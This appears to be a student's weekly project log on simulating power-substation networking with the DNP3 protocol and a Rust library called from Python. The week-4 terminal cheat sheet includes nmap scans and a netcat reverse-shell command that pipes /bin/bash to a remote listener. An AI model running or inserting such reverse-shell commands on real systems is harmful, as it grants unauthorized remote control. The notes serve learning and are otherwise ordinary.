# Spring 2025
## Week 1
* 1st meeting on Thursday, 1/9
> Introduction to team; joined the Discord Server and completed the welcome quiz
> Learned basics about power grid and maintenance
* Individual time
> Read through syllabus; added important dates to calendar

## Week 2

* 2nd meeting on Thursday, 1/16
> Joined the Device Modeling sub-team, chose extra meeting date (Firdays, 4pm)
* Introduction to kick-off presentation requirements
> Learned more about specific tasks within Overall team
> ROS (robot operating system simulator)
> HELICS (program that coordinates and interfaces other simulation programs)
> Gridlab D (physics simulator)
> Gazebo (physical visualization simulator)
> Individual time
 
## Week 3
* Task 1 - DNP3 Documantation
> Kaden provided a reading for DNP3, to gain better understanding of DNP3 protocol, library, and usage.


### DNP3 Documantation 

* Goal - Model how networking works in a substation (and potentially between multiple substations). The long term goal is to do security research on substation networking, but that will come after we've established an accurate simulation.

Quick run down on OSI layers

<img width="354" alt="image" src="https://github.com/user-attachments/assets/6e3668ae-0ddc-4a6a-b389-ae99b176f639" />

### DNP3

DNP3 is a specialized networking protocol made for communication within a substation. We use DNP3 over the TCP/IP stack, but DNP3 can also run independently of TCP/IP, using its own link layer and transport layer. DNP3 packets still contain this link and transport layer information as a historic relic.

* Important Links
> Networking branch - https://github.com/cps-vip/cps-cosimulation-env/tree/Networking_team
<img width="400" alt="image" src="https://github.com/user-attachments/assets/abbf307a-cc55-436a-9923-5a6397747b44" />

> Master file - https://github.com/cps-vip/cps-cosimulation-env/blob/Networking_team/device_modeling/src/station_level/master.py
<img width="304" alt="image" src="https://github.com/user-attachments/assets/2d0dd403-e9a6-45b0-8f2b-cdd4a64d17ca" />

> Outstation - https://github.com/cps-vip/cps-cosimulation-env/blob/Networking_team/device_modeling/src/dnp3/dnp3_outstation.py
<img width="322" alt="image" src="https://github.com/user-attachments/assets/66c44dad-de71-4a86-9888-0b198f495dca" />

There are two ways to call the Rust library from Python:

1) Use a third-party library like PyO3 and Maturin to directly call Rust from Python, or
2) Utilize one of the existing foreign function interfaces (FFI)

Kaden used the 2nd option

The Rust library exposes functions that you can call from C, which we then call from Python. Kaden created an [example repo](https://github.com/cps-vip/dnp3-example) to demonstrate this working.

<img width="876" alt="image" src="https://github.com/user-attachments/assets/b441df43-5d2f-49d4-9791-b1b3cd4f10d8" />

### Where to Start
*  While not necessary for what we are doing, get the simple_gridlabd_example working (see the instructions on the main README for this repo) - WORKING
* Read up on the OSI model and TCP/IP basics if you aren’t already familiar - DONE
*  Learn the basics of DNP3 Take a look at the [Rust library's documentation](https://docs.stepfunc.io/dnp3/1.6.0/guide/docs/dnp3/) - WORKING
* Understand what's happening in the DNP3 [example repo](https://github.com/cps-vip/dnp3-example) - 


**Potential Areas of Work**

**Understanding DNP3 better** - Most of the stuff we’ve worked on so far hasn’t required knowing how you use DNP3 in practice since the Rust library handles all of that for us. Having someone proficient in DNP3 would be extremely useful, even if it’s just to explain details to the people who will be implementing it.

**Python API and Implementation** - We need to determine how a substation device will interface with the Rust library. This involves creating more methods in the [Outstation class](https://github.com/cps-vip/cps-cosimulation-env/blob/Networking_team/device_modeling/src/dnp3/dnp3_outstation.py) that individual devices can call.

**C work** - Since we call the Rust library through the C FFI, we need to do some work in C. This mostly involves wrapping the existing C functions in a way that’s easier to call from Python.

**HELICS integration** - Somehow, the substation needs to communicate with the rest of the cosimulation through HELICS. We need to determine how to do this. For example, does every substation device publish to HELICS, or does everything go through the Master station? Another problem here is timing - we want **DNP3 timestamps** to be consistent with the rest of the cosimulation.

**Human-Machine Interface** - Real substations have GUIs to interact with the devices in the substation. Currently, we have no progress or even a starting point for this, but it will need to be done at some point.

**Inter-substation and inter-protocol communication** - So far, we are building code around one substation and one communication protocol. In the future, we may want to be able to model multiple substations and other protocols. The current design accommodates inter-substation communication by having the Master inherit from the Substation class, and inter-protocol communication can be done through a data concentrator device. This is long-term and so lower priority.


DNP3- Research 

DNP3 (Distributed Network Protocol) is a communication protocol for SCADA systems in utilities (electric, water).

* Efficient: Handles large data with low latency.
* Reliable: Ensures error-checked, validated data.
* Interoperable: Connects devices from different manufacturers.
* Secure: Modern versions support encryption/authentication.


DNP3 (Distributed Network Protocol) is like the “language” that devices in a utility network (power, water, etc.) use to talk to each other. It’s commonly used in SCADA systems (those big control systems that keep critical infrastructure running).

1. Using DNP3 in Python:
Substation devices are programmed in Python. To use DNP3 with Python, they needed a library.
Two libraries existed before: **dnp3-python** and **pydnp3**. Both relied on a tool called opendnp3, but that tool was discontinued in 2022.

2. Switch to Rust:
The maintainers of opendnp3 (Step Function I/O) created a new library written in Rust, called simply DNP3.
Since there wasn’t a direct way to use this new Rust-based library in Python, the team decided to build a Python wrapper for it.

3. How did they connect Rust to Python?
They used an FFI (Foreign Function Interface) approach. This means they treated the Rust library as if it were a C library (because Rust can expose C-compatible functions). Then, Python can call those C functions, indirectly using Rust.


### DEVICES ??????? What Devices, or devices that Chungman and Maria are working on?
-  sensors 
-  breakers 
-  other control devices used in utilities like electricity and water systems.

**Master:** This is the central controller or device that sends requests for data and controls the outstations.
**Outstation:** These are the field devices (sensors, relays, remote terminal units) that respond to requests from the master. They collect and report data such as temperatures, voltages, etc.

**Data Points**
1. binaryValue (c_bool): (1 for ON, 0 for OFF).
2. doubleBitBinaryValue (c_uint32): An enumerated value (usually 0-3)
3. binaryOutputStatusValue (c_bool): Similar to binaryValue but  (ON or OFF).
4. counterValue (c_uint32): A 32-bit unsigned integer, representing a counter 
5. frozenCounterValue (c_uint32): Similar to counterValue, but the counter is "frozen" (i.e., a snapshot of the counter's value taken at a certain time).
6. analogValue (c_double): A double-precision floating-point value representing analog measurements, such as temperature, voltage, etc.
7. analogOutputStatusValue (c_double): Similar to analogValue, but for analog outputs. It can represent things like the current output status of a control.

MASTER DNP3

- The **client_state_on_change** callback handles client state changes, which prints the new state whenever it changes. 
- The **port_state_on_change** callback is structured well for printing port state changes
STEP 1
<img width="727" alt="image" src="https://github.com/user-attachments/assets/79c2da30-9961-4079-bea2-d364c5035c68" />

<img width="1038" alt="image" src="https://github.com/user-attachments/assets/92486e72-54e9-4137-9b35-61b68b238511" />

# Week 4 
## Bash & zsh Terminals
### Basic Navigation & File Management
- pwd	Print the current directory.
- ls	List files in the directory.
- ls -la	List all files, including hidden, with details.
- cd <dir>	                Change directory.
- cd -	                        Go back to the last directory.
- mkdir <dir>	                Create a new directory.
- touch <file>              	Create an empty file.
- rm <file>	                Remove a file.
- rm -rf <dir>              	Force delete a directory and its contents.
- cp <source> <destination>	Copy files or directories.
- mv <source> <destination>	Move or rename files.

### Process Management
- top or htop.   Display active processes (htop is more user-friendly).
- kill <PID>.    Terminate a process by PID. 
- kill -9 <PID>  Force kill a process. 
- jobs           List background jobs. 
- fg <job_id>         Bring a background job to the foreground.
- bg <job_id>.        Resume a job in the background.
- nohup <command> &   Run a command immune to logouts.


### Netwokring commands 
- curl -O <URL>	        Download a file from a URL.
- wget <URL>	        Another way to download files.
- ping <host>	        Test connectivity to a host.
- traceroute <host>	Show the route packets take to a host.
- netstat -tulnp	Show open ports.

#### Basic Network Information
ifconfig           # Show network interfaces (deprecated, use ip instead)
ip a               # Display IP addresses and interfaces
ip r               # Show routing table
hostname -I        # Show local IP address
whois <domain>     # Get WHOIS information of a domain
dig <domain>       # Get DNS records of a domain
nslookup <domain>  # Query a domain’s IP address
arp -a             # Show ARP table (IP-MAC mappings)
iwconfig           # Show wireless interface details (for Wi-Fi)

#### Network Scanning & Analysis
- nmap -sP 192.168.1.0/24  # Scan active devices in a subnet
- nmap -sV <IP>            # Scan open ports and detect service versions
- nmap -A <IP>             # Run aggressive scan (detect OS, services)
- tcpdump -i eth0          # Capture packets on interface eth0
- tcpdump -nn port 80      # Capture HTTP traffic
- wireshark                # Open Wireshark (GUI packet analyzer)
- netstat -tulnp           # Show all listening ports and associated processes
- ss -tulnp                # Faster alternative to netstat
- lsof -i :80              # List processes using port 80

#### Network Troubleshooting
- ping <host>              # Check if a host is reachable
- traceroute <host>        # Show the path packets take
- mtr <host>               # Real-time traceroute with stats
- curl -I <URL>            # Get HTTP headers of a URL
- wget --spider <URL>      # Check if a website is accessible
- telnet <IP> <port>       # Test if a port is open
- nc -zv <IP> <port>       # Another way to check if a port is open
- ethtool eth0             # Get information about Ethernet interfaces
- ip link set eth0 down    # Disable an interface
- ip link set eth0 up      # Enable an interface

#### Port Forwarding & Reverse Shells
- ssh user@host                   # Connect to a remote host via SSH
- scp file.txt user@host:/path/    # Securely copy a file over SSH
- rsync -avz file.txt user@host:/path/  # Sync files over SSH
- ssh -L 8080:localhost:80 user@host   # Forward local port 8080 to remote port 80
- nc -lvnp 4444                  # Listen for incoming connections (reverse shell)
- nc <IP> 4444 -e /bin/bash      # Send a reverse shell to listener on <IP>:4444

#### Firewall & Security
- iptables -L                    # List all firewall rules
- iptables -A INPUT -p tcp --dport 22 -j DROP  # Block SSH (port 22) access
- ufw enable                     # Enable UFW firewall (if installed)
- ufw allow 80/tcp               # Allow HTTP traffic
- fail2ban-client status         # Show banned IPs (if Fail2Ban is installed)

#### Advanced Tricks & One-Liners
- nc -lvp 8080 > file.txt        # Receive a file over Netcat
- echo "GET / HTTP/1.1" | nc google.com 80  # Manually send an HTTP request
- tcpdump -i eth0 port 443 -w capture.pcap  # Capture HTTPS traffic to a file
- cat /proc/net/tcp              # Show raw TCP connections

#### Network Speed & Performance
- iperf -s                 # Start an iperf server (for speed testing)
- iperf -c <server>        # Connect to an iperf server and test speed
- wget --output-document=/dev/null http://speedtest.net  # Quick download speed test


# Working on Example 
 Exsmple : https://github.com/cps-vip/dnp3-example






